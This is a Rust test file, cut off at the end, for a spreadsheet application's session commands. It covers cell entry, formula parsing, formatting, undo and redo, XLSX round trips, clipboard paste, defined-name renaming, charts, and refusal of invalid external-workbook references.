use gridcraft_core::{CellRef, Value};
use serde_json::{Value as Json, json};

use crate::Session;

mod formulatext;

thread_local! {
    /// Copies of a document's undo and redo history `execute` has taken on this thread.
    pub(crate) static HISTORY_COPIES: std::cell::Cell<usize> = const { std::cell::Cell::new(0) };
}

fn s() -> Session {
    let mut s = Session::new();
    s.new_workbook();
    s
}

fn v(s: &Session, a: &str) -> Value {
    s.doc().unwrap().wb.active().unwrap().value(CellRef::parse(a).unwrap())
}

/// Adds a defined name directly, as an imported file can hold one: `formulas.defineName`
/// refuses a name a table already uses, which a malformed workbook can still contain.
pub(crate) fn seed_name(s: &mut Session, name: &str, scope: Option<usize>, formula: &str) {
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).names.push(gridcraft_model::DefinedName {
        name: name.into(),
        scope,
        formula: formula.into(),
        comment: String::new(),
        hidden: false,
        uid: gridcraft_model::DefinitionUid::fresh(),
        legacy_grid: false,
    });
}

#[test]
fn format_cells_reading_order_survives_undo_and_xlsx() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "مرحبا 123 ABC"})).unwrap();
    s.execute("home.bold", json!({"range": "A1"})).unwrap();
    s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": "RightToLeft"}}})).unwrap();
    let alignment = |s: &Session| {
        let d = s.doc().unwrap();
        let style = d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::new(0, 0)));
        assert!(style.font.bold);
        serde_json::to_value(style.align).unwrap()
    };
    assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    s.execute("edit.undo", json!({})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
    s.execute("edit.redo", json!({})).unwrap();
    assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    for order in [json!("invalid"), json!(2)] {
        assert!(s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": order}}})).is_err());
        assert_eq!(alignment(&s)["reading_order"], "RightToLeft");
    }
    let wb = &s.doc().unwrap().wb;
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(wb).unwrap()).unwrap();
    let cell = CellRef::new(0, 0);
    assert_eq!(reopened.styles.get(reopened.active().unwrap().style_id(cell)), wb.styles.get(wb.active().unwrap().style_id(cell)));
    assert_eq!(reopened.active().unwrap().value(cell), Value::text("مرحبا 123 ABC"));
    for order in ["LeftToRight", "Context"] {
        s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": order}}})).unwrap();
        assert_eq!(alignment(&s)["reading_order"], order);
    }
    s.execute("home.formatCells", json!({"range": "A1", "style": {"align": {"reading_order": null}}})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
    s.execute("edit.undo", json!({})).unwrap();
    assert_eq!(alignment(&s)["reading_order"], "Context");
    s.execute("edit.redo", json!({})).unwrap();
    assert!(alignment(&s)["reading_order"].is_null());
}

#[test]
fn entering_empty_cells_preserves_whole_sheet_formatting() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "existing"})).unwrap();
    s.execute("selection.set", json!({"range": "A1:XFD1048576"})).unwrap();
    s.execute("home.alignCenter", json!({})).unwrap();
    let border = gridcraft_model::BorderLine { style: gridcraft_model::BorderStyle::Thin, color: gridcraft_model::Color::Auto };
    s.execute("home.formatCells", json!({"style": {"borders": {"top": border, "bottom": border, "left": border, "right": border}}})).unwrap();
    let expected = {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("B1").unwrap())).clone()
    };
    assert_eq!(expected.align.h, gridcraft_model::HAlign::Center);
    for (cell, input) in [("A1", "edited"), ("B1", "new"), ("C1", "=1+2"), ("XFD1048576", "edge")] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        let d = s.doc().unwrap();
        assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())), &expected, "{cell}");
    }
    s.execute("range.setValues", json!({"range": "D1", "values": [["text", 7, true]]})).unwrap();
    for cell in ["D1", "E1", "F1"] {
        let d = s.doc().unwrap();
        assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse(cell).unwrap())), &expected, "{cell}");
    }
    s.execute("edit.undo", json!({})).unwrap();
    assert!(v(&s, "D1").is_empty());
    s.execute("edit.redo", json!({})).unwrap();
    let d = s.doc().unwrap();
    assert_eq!(d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("D1").unwrap())), &expected);
    assert_eq!(d.wb.active().unwrap().cells.len(), 7);
    let (reopened, _) = gridcraft_xlsx::read_xlsx(&gridcraft_xlsx::write_xlsx(&d.wb).unwrap()).unwrap();
    for cell in ["A1", "B1", "C1", "D1", "E1", "F1", "G1", "XFD1048576"] {
        assert_eq!(
            reopened.styles.get(reopened.active().unwrap().style_id(CellRef::parse(cell).unwrap())),
            &expected,
            "{cell} after XLSX round trip"
        );
    }
}

#[test]
fn pasted_currency_text_keeps_the_number_from_the_clipboard_html() {
    // #257: "Rp10,000.00" copied from Excel for the web / LibreOffice Calc pasted as text. Their
    // clipboard HTML records the number (x:num, sdval); paste keeps it and shows the same text.
    let mut s = s();
    let text = "Rp10,000.00\tRp2,500.50\tLabel\n";
    let html =
        r#"<table><tr><td x:num="10000">Rp10,000.00</td><td sdval="2500.5" sdnum="1033;0;x"><font>Rp2,500.50</font></td><td>Label</td></tr></table>"#;
    s.execute("edit.paste", json!({"at": "A1", "text": text, "html": html})).unwrap();
    assert_eq!(v(&s, "A1"), Value::number(10000.0));
    assert_eq!(v(&s, "B1"), Value::number(2500.5));
    assert_eq!(v(&s, "C1"), Value::text("Label"));
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("A1").unwrap()), "Rp10,000.00");
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("B1").unwrap()), "Rp2,500.50");

    // HTML that doesn't show the same text (left over from another copy) changes nothing; without
    // HTML the text stays text, as typing it would in an en-US locale.
    let stale = r#"<table><tr><td x:num="7">Rp7.00</td></tr></table>"#;
    s.execute("edit.paste", json!({"at": "A3", "text": "Rp10,000.00", "html": stale})).unwrap();
    s.execute("edit.paste", json!({"at": "A4", "text": "Rp10,000.00"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::text("Rp10,000.00"));
    assert_eq!(v(&s, "A4"), Value::text("Rp10,000.00"));
}

#[test]
fn pasting_html_with_huge_spans_reads_only_the_text_shape() {
    // #2171: a web page's clipboard HTML with enormous colspan/rowspan crashed paste (OOM). The
    // HTML is now read only as far as the tab-separated text reaches; its numbers still apply.
    let mut s = s();
    let row = "<tr><td colspan=16384 rowspan=1048576 x:num='5'>Rp5</td><td colspan=999999999999>x</td></tr>";
    let html = format!("<table>{}</table>", row.repeat(100_000));
    let r = s.execute("edit.paste", json!({"at": "B2", "text": "Rp5\tnext\nlast", "html": html})).unwrap();
    assert_eq!(r, json!({"rows": 2, "cols": 2}));
    assert_eq!(v(&s, "B2"), Value::number(5.0));
    assert_eq!(v(&s, "C2"), Value::text("next"));
    assert_eq!(v(&s, "B3"), Value::text("last"));
}

#[test]
fn editing_a_name_renames_it_in_formulas() {
    // Name Manager › Edit…: `oldName` edits the name in place; formulas that use it follow.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "21"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Price", "refersTo": "=Sheet1!$A$1"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Other", "refersTo": "=1"})).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=Price*2"})).unwrap();
    let err = s.execute("formulas.defineName", json!({"name": "Other", "refersTo": "=Sheet1!$A$1", "oldName": "Price"}));
    assert!(err.is_err(), "renaming onto another existing name is refused");
    s.execute("formulas.defineName", json!({"name": "Cost", "refersTo": "=Sheet1!$A$1", "comment": "unit", "oldName": "Price"})).unwrap();
    let d = s.doc().unwrap();
    let names: Vec<&str> = d.wb.names.iter().map(|n| n.name.as_str()).collect();
    assert_eq!(names, ["Other", "Cost"]);
    let b1 = d.wb.active().unwrap().cell(CellRef::parse("B1").unwrap()).and_then(|c| c.formula.clone()).unwrap();
    assert_eq!(b1.text(), "Cost*2");
    assert_eq!(v(&s, "B1"), Value::number(42.0));
    assert!(s.execute("formulas.defineName", json!({"name": "X", "oldName": "Missing"})).is_err());
}

/// A LET or LAMBDA local is not the defined name: renaming the name leaves a local of the same
/// name alone, in cells and in rules.
#[test]
fn renaming_a_name_leaves_let_and_lambda_locals_alone() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=2"})).unwrap();
    s.execute("cell.set", json!({"cell": "A1", "input": "=LET(Rate, 3, Rate*10)+Rate"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "=LAMBDA(Rate, Rate+1)(Rate)"})).unwrap();
    s.execute(
        "home.conditionalFormat",
        json!({"range": "B1:B3", "rule": {"type": "expression", "formula": "=LET(Rate, 1, Rate)<Rate"}, "style": {"fill": "#FFC7CE"}}),
    )
    .unwrap();
    s.execute("formulas.defineName", json!({"name": "Fee", "refersTo": "=2", "oldName": "Rate"})).unwrap();
    let formula = |s: &Session, at: &str| {
        s.doc().unwrap().wb.sheets[0].cell(CellRef::parse(at).unwrap()).and_then(|c| c.formula.clone()).unwrap().text().into_owned()
    };
    assert_eq!(formula(&s, "A1"), "LET(Rate,3,Rate*10)+Fee");
    assert_eq!(formula(&s, "A2"), "LAMBDA(Rate,Rate+1)(Fee)");
    assert_eq!(v(&s, "A1"), Value::number(32.0));
    let rule = match &s.doc().unwrap().wb.sheets[0].cond_formats[0].rule {
        gridcraft_model::CfRule::Expression { formula, .. } => formula.trim_start_matches('=').to_string(),
        other => panic!("{other:?}"),
    };
    assert_eq!(rule, "LET(Rate,1,Rate)<Fee");
}

/// Renaming a name to one a LET local already uses where the name occurs would make the local
/// capture it: the rename is refused and changes nothing.
#[test]
fn renaming_a_name_onto_a_let_local_is_refused() {
    let mut s = s();
    s.execute("formulas.defineName", json!({"name": "Rate", "refersTo": "=2"})).unwrap();
    s.execute("data.validation", json!({"range": "C1:C3", "type": "custom", "formula1": "=LET(Total, 1, Rate*Total)>0"})).unwrap();
    let before = s.doc().unwrap().wb.clone();
    let err = s.execute("formulas.defineName", json!({"name": "Total", "refersTo": "=2", "oldName": "Rate"}));
    assert!(err.is_err(), "the LET local would capture the renamed name");
    assert!(std::sync::Arc::ptr_eq(&s.doc().unwrap().wb, &before) || *s.doc().unwrap().wb == *before);
    assert_eq!(s.doc().unwrap().wb.names[0].name, "Rate");
    assert_eq!(s.doc().unwrap().wb.sheets[0].validations[0].f1.trim_start_matches('='), "LET(Total, 1, Rate*Total)>0");
}

/// A sheet-level name's unqualified references are read on its sheet, so they move with edits
/// there, and stay put for edits on other sheets.
#[test]
fn a_sheet_level_name_follows_edits_on_its_sheet() {
    let mut s = s();
    s.execute("home.insertSheet", json!({"name": "Other", "before": 1})).unwrap();
    s.execute("range.setValues", json!({"range": "Sheet1!A2", "values": [[5]]})).unwrap();
    s.execute("formulas.defineName", json!({"name": "LocalRef", "refersTo": "=$A$2", "scope": "Sheet1"})).unwrap();
    let formula = |s: &Session| s.doc().unwrap().wb.names.iter().find(|n| n.name == "LocalRef").unwrap().formula.clone();
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Other"})).unwrap();
    assert_eq!(formula(&s), "$A$2");
    s.execute("home.insertRows", json!({"rows": "1:1", "sheet": "Sheet1"})).unwrap();
    assert_eq!(formula(&s), "$A$3");
    s.execute("sheet.activate", json!({"sheet": 0})).unwrap();
    s.execute("cell.set", json!({"cell": "C1", "input": "=LocalRef"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::number(5.0));
}

#[test]
fn chart_recommendations_follow_the_data_shape() {
    // #215: Recommended Charts lists chart types for the data; programmatic insert stays dialog-free.
    let mut s = s();
    let kinds = |s: &mut Session, range: &str| -> Vec<String> {
        let r = s.execute("insert.chartRecommendations", json!({"range": range})).unwrap();
        r.as_array().unwrap().iter().map(|x| format!("{}{}", x["type"].as_str().unwrap(), x["subtype"].as_str().unwrap())).collect()
    };
    s.execute("range.setValues", json!({"range": "A1", "values": [["Fruit", "Sales"], ["Apples", 5], ["Pears", 3], ["Plums", 2]]})).unwrap();
    assert_eq!(kinds(&mut s, "A1:B4"), ["column", "bar", "pie", "doughnut", "linemarkers"]);
    s.execute("range.setValues", json!({"range": "D1", "values": [[1, 2], [2, 4.5], [3, 5.5], [4, 9]]})).unwrap();
    assert_eq!(kinds(&mut s, "D1:E4").first().map(String::as_str), Some("scatter"), "two numeric columns: scatter first");
    s.execute("range.setValues", json!({"range": "G1", "values": [["Q", "North", "South"], ["Q1", 1, -2], ["Q2", 3, 4]]})).unwrap();
    let multi = kinds(&mut s, "G1:I3");
    assert_eq!(multi.first().map(String::as_str), Some("column"));
    assert!(!multi.iter().any(|k| k == "pie"), "several series: no pie");
    assert!(s.execute("insert.chartRecommendations", json!({"range": "K1:K3"})).is_err(), "no numbers, no chart");

    // Without a type the command inserts the first recommendation; with one, that type.
    s.execute("insert.recommendedCharts", json!({"range": "D1:E4"})).unwrap();
    s.execute("insert.recommendedCharts", json!({"range": "A1:B4", "type": "pie"})).unwrap();
    let d = s.doc().unwrap();
    let kinds: Vec<_> = d.wb.active().unwrap().charts.iter().map(|c| c.kind).collect();
    assert_eq!(kinds, [gridcraft_model::ChartKind::Scatter, gridcraft_model::ChartKind::Pie]);
    assert!(s.ui_requests.is_empty(), "programmatic calls never open the dialog");
}

#[test]
fn chart_uses_text_first_area_as_categories_for_later_areas() {
    let mut s = s();
    s.execute(
        "range.setValues",
        json!({"range": "A1", "values": [["Mes", "x", "y", "z", "Ventas"], ["Ene", 1, 1, 1, 10], ["Feb", 1, 1, 1, 20], ["Mar", 1, 1, 1, 30], ["Abr", 1, 1, 1, 40]]}),
    )
    .unwrap();

    s.execute("insert.chart", json!({"range": "A1:A5,E1:E5", "type": "pie", "at": "G2"})).unwrap();
    let multi = s.doc().unwrap().wb.active().unwrap().charts.last().unwrap().clone();
    assert_eq!(multi.series.len(), 1);
    assert_eq!(multi.series[0].name.as_deref(), Some("Sheet1!$E$1"));
    assert_eq!(multi.series[0].categories.as_deref(), Some("Sheet1!$A$2:$A$5"));
    assert_eq!(multi.series[0].values, "Sheet1!$E$2:$E$5");

    s.execute("insert.chart", json!({"range": "D1:E5", "type": "pie", "at": "G20"})).unwrap();
    let contiguous = s.doc().unwrap().wb.active().unwrap().charts.last().unwrap().clone();
    assert_eq!(contiguous.series.len(), 2);
    assert_eq!(contiguous.series[0].name.as_deref(), Some("Sheet1!$D$1"));
    assert_eq!(contiguous.series[0].values, "Sheet1!$D$2:$D$5");
    assert_eq!(contiguous.series[1].name.as_deref(), Some("Sheet1!$E$1"));
    assert_eq!(contiguous.series[1].values, "Sheet1!$E$2:$E$5");
}

#[test]
fn chart_category_axis_from_blank_corner_and_select_data() {
    // #287: numeric X values must be the category axis, not a series of their own.
    let mut s = s();
    let series = |s: &Session| -> Vec<(Option<String>, String)> {
        let d = s.doc().unwrap();
        d.wb.active().unwrap().charts.last().unwrap().series.iter().map(|x| (x.categories.clone(), x.values.clone())).collect()
    };
    // A blank top-left cell marks the first column as category labels, numbers or not.
    s.execute("range.setValues", json!({"range": "A1", "values": [[null, "Sales"], [2020, 5], [2021, 7], [2022, 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "A1:B4", "type": "line"})).unwrap();
    assert_eq!(series(&s), [(Some("Sheet1!$A$2:$A$4".to_string()), "Sheet1!$B$2:$B$4".to_string())]);

    // With a "Year" header the year column is a series, as before; Select Data fixes it:
    // Horizontal (Category) Axis Labels and Remove on the year series.
    s.execute("range.setValues", json!({"range": "D1", "values": [["Year", "Sales"], [2020, 5], [2021, 7], [2022, 9]]})).unwrap();
    s.execute("insert.chart", json!({"range": "D1:E4", "type": "line"})).unwrap();
    assert_eq!(series(&s).len(), 2);
    assert!(s.execute("chart.selectData", json!({})).is_err(), "nothing to change");
    assert!(s.execute("chart.selectData", json!({"categories": "not a range"})).is_err());
    s.execute("chart.selectData", json!({"categories": "=D2:D4", "removeSeries": [0, 7]})).unwrap();
    assert_eq!(series(&s), [(Some("Sheet1!$D$2:$D$4".to_string()), "Sheet1!$E$2:$E$4".to_string())]);
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    let data = gridcraft_chart::resolve(&d.wb, d.wb.active_sheet(), sh.charts.last().unwrap());
    assert_eq!(data.categories, ["2020", "2021", "2022"]);
    // The last series can't be removed; "" clears the labels.
    s.execute("chart.selectData", json!({"categories": "", "removeSeries": [0]})).unwrap();
    assert_eq!(series(&s), [(None, "Sheet1!$E$2:$E$4".to_string())]);
}

#[test]
fn entry_and_text_paste_use_inherited_formats_and_cell_overrides() {
    let mut s = s();
    s.execute("home.bold", json!({"range": "B:B", "on": true})).unwrap();
    s.execute("home.formatCells", json!({"range": "3:3", "style": {"num_fmt": "@", "font": {"italic": true}}})).unwrap();
    s.execute("home.fontColor", json!({"range": "B3", "color": "#FF0000"})).unwrap();
    let expected = {
        let d = s.doc().unwrap();
        d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("B3").unwrap())).clone()
    };
    s.execute("cell.set", json!({"cell": "B3", "input": "=1+2"})).unwrap();
    s.execute("cell.set", json!({"cell": "C3", "input": "00123"})).unwrap();
    s.execute("edit.paste", json!({"at": "D3", "text": "=2+3\t00456"})).unwrap();
    assert_eq!(v(&s, "B3"), Value::text("=1+2"));
    assert_eq!(v(&s, "C3"), Value::text("00123"));
    assert_eq!(v(&s, "D3"), Value::text("=2+3"));
    assert_eq!(v(&s, "E3"), Value::text("00456"));
    s.execute("cell.set", json!({"cell": "B4", "input": "12%"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(d.wb.styles.get(sh.style_id(CellRef::parse("B3").unwrap())), &expected);
    for cell in ["C3", "D3", "E3"] {
        let st = d.wb.styles.get(sh.style_id(CellRef::parse(cell).unwrap()));
        assert!(st.font.italic);
        assert!(!st.font.bold, "row style takes precedence over column style");
        assert_eq!(st.num_fmt.as_str(), "@");
    }
    let percent = d.wb.styles.get(sh.style_id(CellRef::parse("B4").unwrap()));
    assert!(percent.font.bold);
    assert_ne!(percent.num_fmt.as_str(), "General");
}

#[test]
fn enter_values_and_formulas() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "10"})).unwrap();
    s.execute("cell.set", json!({"cell": "A2", "input": "32"})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "=sum(a1:a2"})).unwrap();
    assert_eq!(v(&s, "A3"), Value::Number(42.0));
    assert!(s.execute("cell.set", json!({"cell": "A4", "input": "=1+*2"})).is_err());
    s.execute("cell.set", json!({"cell": "B1", "input": "12%"})).unwrap();
    let d = s.doc().unwrap();
    let sh = d.wb.active().unwrap();
    assert_eq!(crate::display::cell_text(&d.wb, sh, CellRef::parse("B1").unwrap()), "12%");
}

#[test]
fn a_leading_plus_or_minus_starts_a_formula() {
    // #2023: like Excel (and Lotus 1-2-3 before it), typing `+5+4` enters the formula `=+5+4`.
    let mut s = s();
    let input = |s: &Session, a: &str| s.doc().unwrap().wb.active().unwrap().cell(CellRef::parse(a).unwrap()).map(|c| c.input_text());
    for (cell, typed, value) in [
        ("A1", "+5+4", 9.0),
        ("A2", "-5+4", -1.0),
        ("A3", "--5", 5.0),
        ("A4", "-3/4", -0.75),
        ("A5", "+A1*2", 18.0),
        ("A6", "-(A1)", -9.0),
        ("A7", "+1/30", 1.0 / 30.0),
        ("A8", "-1/30", -1.0 / 30.0),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": typed})).unwrap_or_else(|e| panic!("{typed}: {e}"));
        assert_eq!(input(&s, cell), Some(format!("={typed}")), "{typed}");
        assert_eq!(v(&s, cell), Value::Number(value), "{typed}");
    }
    // A signed number is a number, a lone sign is text, and an apostrophe keeps the text.
    for (typed, value) in [
        ("+5", Value::Number(5.0)),
        ("-5", Value::Number(-5.0)),
        ("-12%", Value::Number(-0.12)),
        ("-$5", Value::Number(-5.0)),
        ("-", Value::text("-")),
        ("+", Value::text("+")),
        ("'+5+4", Value::text("+5+4")),
    ] {
        s.execute("cell.set", json!({"cell": "B1", "input": typed})).unwrap();
        assert_eq!(v(&s, "B1"), value, "{typed}");
        assert!(!input(&s, "B1").is_some_and(|t| t.starts_with('=')), "{typed}");
    }
    // Text that would read as a formula is edited with its apostrophe, so confirming the editor
    // unchanged keeps it text; text that wouldn't is edited as it is.
    for (typed, shown) in [
        ("'+5+4", "'+5+4"),
        ("'-5+4", "'-5+4"),
        ("'+1-555-1234", "'+1-555-1234"),
        ("'-abc", "'-abc"),
        ("--", "--"),
        ("+49 170 1234567", "+49 170 1234567"),
        ("+1:30", "+1:30"),
    ] {
        s.execute("cell.set", json!({"cell": "B2", "input": typed})).unwrap();
        let before = v(&s, "B2");
        let edit = {
            let d = s.doc().unwrap();
            crate::display::edit_text(&d.wb, d.wb.active().unwrap(), CellRef::parse("B2").unwrap())
        };
        assert_eq!(edit, shown, "{typed}");
        s.execute("cell.set", json!({"cell": "B2", "input": edit})).unwrap();
        assert_eq!(v(&s, "B2"), before, "{typed} stays text after an unchanged edit");
    }
    // As observed in Excel for the web, an entry that doesn't read as a formula stays text, and
    // one that does but names nothing known is #NAME?. Only `=` entries are refused.
    for typed in ["--", "-----", "+5+", "+49 170 1234567", "+1:30"] {
        s.execute("cell.set", json!({"cell": "C1", "input": typed})).unwrap_or_else(|e| panic!("{typed}: {e}"));
        assert_eq!(v(&s, "C1"), Value::text(typed), "{typed}");
        assert_eq!(input(&s, "C1").as_deref(), Some(typed), "{typed}");
    }
    s.execute("cell.set", json!({"cell": "C2", "input": "- item"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Error(gridcraft_core::CellError::Name));
    // Excel for the web keeps `+1:30` as text (above) but reads `-1:30` as a formula (rows 1 to 30).
    s.execute("cell.set", json!({"cell": "C40", "input": "-1:30"})).unwrap();
    assert_eq!(input(&s, "C40").as_deref(), Some("=-1:30"));
    let e = s.execute("cell.set", json!({"cell": "C1", "input": "=--"})).unwrap_err().to_string();
    assert!(e.contains("problem with this formula"), "{e}");
    assert_eq!(v(&s, "C1"), Value::text("+1:30"), "a refused entry keeps the cell");
    // Pasted or split by Text to Columns, the same rule applies.
    s.execute("edit.paste", json!({"at": "D1", "text": "--\t-5+4\n"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::text("--"));
    assert_eq!(v(&s, "E1"), Value::Number(-1.0));
    s.execute("cell.set", json!({"cell": "F1", "input": "a,--,b"})).unwrap();
    s.execute("data.textToColumns", json!({"range": "F1", "delimiters": [","]})).unwrap();
    assert_eq!([v(&s, "F1"), v(&s, "G1"), v(&s, "H1")], [Value::text("a"), Value::text("--"), Value::text("b")]);
}

#[test]
fn formulas_with_the_wrong_argument_count_are_refused_on_entry() {
    // #363: =DATEDIF(start, end) was stored and showed #VALUE!. Like Excel, entry refuses it and
    // the message gives the signature, so the missing unit argument is visible.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "kept"})).unwrap();
    for (input, word) in [
        ("=DATEDIF(DATE(2024,1,1),DATE(2024,3,15))", "few"),
        ("=1+DATE(2024,1)", "few"),
        ("=SUM()", "few"),
        ("=IFERROR(1,LEFT(\"a\",1,2,3))", "many"),
        ("=datedif(1,2,\"D\",4)", "many"),
    ] {
        let e = s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap_err().to_string();
        assert!(e.contains(&format!("too {word} arguments")), "{input}: {e}");
        assert_eq!(v(&s, "A1"), Value::text("kept"), "{input} must not replace the cell");
    }
    let e = s.execute("cell.set", json!({"cell": "A1", "input": "=DATEDIF(1,2)"})).unwrap_err().to_string();
    assert!(e.contains("DATEDIF(start_date, end_date, unit)"), "{e}");
    // Correct counts, optional arguments left empty, special forms, LAMBDA names and unknown
    // functions (#NAME?) still enter.
    s.execute("formulas.defineName", json!({"name": "TWICE", "refersTo": "=LAMBDA(x,x*2)"})).unwrap();
    for (cell, input) in [
        ("B1", "=DATEDIF(DATE(2024,1,1),DATE(2024,3,15),\"D\")"),
        ("B2", "=IF(TRUE,1)"),
        ("B3", "=LET(a,1,b,2,a+b)"),
        ("B4", "=TWICE(4)"),
        ("B5", "=NOSUCHFUNCTION(1,2,3)"),
        ("B6", "=ROUND(2.5,)"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap_or_else(|e| panic!("{input}: {e}"));
    }
    assert_eq!(v(&s, "B1"), Value::Number(74.0));
    assert_eq!(v(&s, "B4"), Value::Number(8.0));
    // Pasted text that isn't a valid formula stays text, as it does for a parse error.
    s.execute("edit.paste", json!({"at": "C1", "text": "=DATEDIF(1,2)\n"})).unwrap();
    assert_eq!(v(&s, "C1"), Value::text("=DATEDIF(1,2)"));
}

#[test]
fn typed_references_to_workbooks_that_are_not_linked_are_refused_on_entry() {
    // A file saved with `[2]Sheet1!A1` and only one external link (or `[1]…` and none) can't be
    // opened by Excel 365, which refuses such an index on entry.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "kept"})).unwrap();
    let refused = |s: &mut Session, input: &str| {
        let e = s.execute("cell.set", json!({"cell": "A1", "input": input})).unwrap_err().to_string();
        assert!(e.contains("There's a problem with this formula"), "{input}: {e}");
        assert_eq!(v(s, "A1"), Value::text("kept"), "{input} must not replace the cell");
    };
    for input in [
        "=[1]Sheet1!A1",
        "='[1]My Sheet'!A1:B2",
        "=SUM([1]Jan:Dec!A1)",
        "=[1]!Rates",
        "=[99999999999999999999]Sheet1!A1",
        // Either end of a sheet range, and bracketed prefixes that aren't an index.
        "='Sheet1:[5]Dec'!A1",
        "='[-1]Sheet1'!A1",
        "='[ 1]Sheet1'!A1",
        "='[Book2.xlsx]Sheet1'!A1",
    ] {
        refused(&mut s, input);
    }
    assert!(s.execute("formulas.defineName", json!({"name": "Linked", "refersTo": "=[1]Sheet1!A1"})).is_err());
    // Conditional formats and data validation can't refer to other workbooks.
    let cf = |f: &str| json!({"range": "A1:A3", "rule": {"type": "expression", "formula": f}});
    assert!(s.execute("home.conditionalFormat", cf("=[3]Sheet1!A1>0")).is_err());
    assert!(s.execute("data.validation", json!({"range": "A1", "type": "list", "formula1": "=[3]Sheet1!A1:A3"})).is_err());
    assert!(s.execute("data.validation", json!({"range": "A1", "type": "custom", "formula1": "=[3]Sheet1!A1>0"})).is_err());
    assert!(s.doc().unwrap().wb.active().unwrap().validations.is_empty() && s.doc().unwrap().wb.active().unwrap().cond_formats.is_empty());
    // One link: `[1]` enters, `[2]` doesn't.
    let link = gridcraft_model::ExternalBook {
        sheets: vec![gridcraft_model::ExternalSheet {
            name: "S".into(),
            cells: vec![(CellRef::parse("A1").unwrap(), Value::Number(5.0))],
            ..Default::default()
        }],
        ..Default::default()
    };
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.external_books = vec![link.clone()].into();
    refused(&mut s, "=[2]Sheet1!A1");
    refused(&mut s, "='[1]Jan:[1]Dec'!A1");
    // Only a defined name can follow a bare `[n]!`: a cell reference there would be to a sheet
    // called `[1]`.
    for input in ["=[1]!A1", "=[1]!$B$2", "=SUM([1]!A1:B2)", "=[0]!A1", "=[1]!#REF!"] {
        refused(&mut s, input);
    }
    assert!(s.execute("formulas.defineName", json!({"name": "BookOnly", "refersTo": "=[1]!A1"})).is_err());
    assert!(s.execute("data.validation", json!({"range": "A1", "type": "custom", "formula1": "=[0]!A1>0"})).is_err());
    // A data bar's formula thresholds are conditional-format formulas too.
    let bar = |f: &str| json!({"range": "A1:A3", "rule": {"type": "dataBar", "min": {"type": "formula", "value": f}}});
    assert!(s.execute("home.conditionalFormat", bar("[2]Sheet1!A1")).is_err());
    assert!(s.execute("home.conditionalFormat", bar("[1]S!A1")).is_err());
    assert!(s.doc().unwrap().wb.active().unwrap().cond_formats.is_empty());
    s.execute("home.conditionalFormat", bar("MIN(A1:A3)")).unwrap();
    s.execute("cell.set", json!({"cell": "B1", "input": "=[1]S!$A$1"})).unwrap();
    assert_eq!(v(&s, "B1"), Value::Number(5.0));
    // JSON doesn't carry the link parts, so it doesn't carry their values either: reopened, the
    // workbook has no link, and a typed `[1]` is refused rather than saved without one.
    let json_bytes = crate::io::save_bytes(&s.doc().unwrap().wb, "book.json").unwrap();
    let (back, _) = crate::io::open_bytes("book.json", &json_bytes).unwrap();
    assert!(back.external_books.is_empty());
    s.execute("formulas.defineName", json!({"name": "Linked", "refersTo": "=[1]Sheet1!A1"})).unwrap();
    // `[0]` is this workbook: entered as the plain reference, showing the local value.
    s.execute("cell.set", json!({"cell": "C1", "input": "7"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "Seven", "refersTo": "=Sheet1!$C$1"})).unwrap();
    for (cell, input, text) in
        [("D1", "=[0]Sheet1!C1*2", "Sheet1!C1*2"), ("D2", "=SUM([0]Sheet1:Sheet1!C1)", "SUM(Sheet1:Sheet1!C1)"), ("D3", "=[0]!Seven*2", "Seven*2")]
    {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
        let d = s.doc().unwrap();
        let f = d.wb.active().unwrap().cell(CellRef::parse(cell).unwrap()).and_then(|c| c.formula.clone()).unwrap();
        assert_eq!(f.text(), text, "{input}");
    }
    assert_eq!((v(&s, "D1"), v(&s, "D2"), v(&s, "D3")), (Value::Number(14.0), Value::Number(7.0), Value::Number(14.0)));
    // A `[0]` name is stored as the local reference, so it follows a sheet rename.
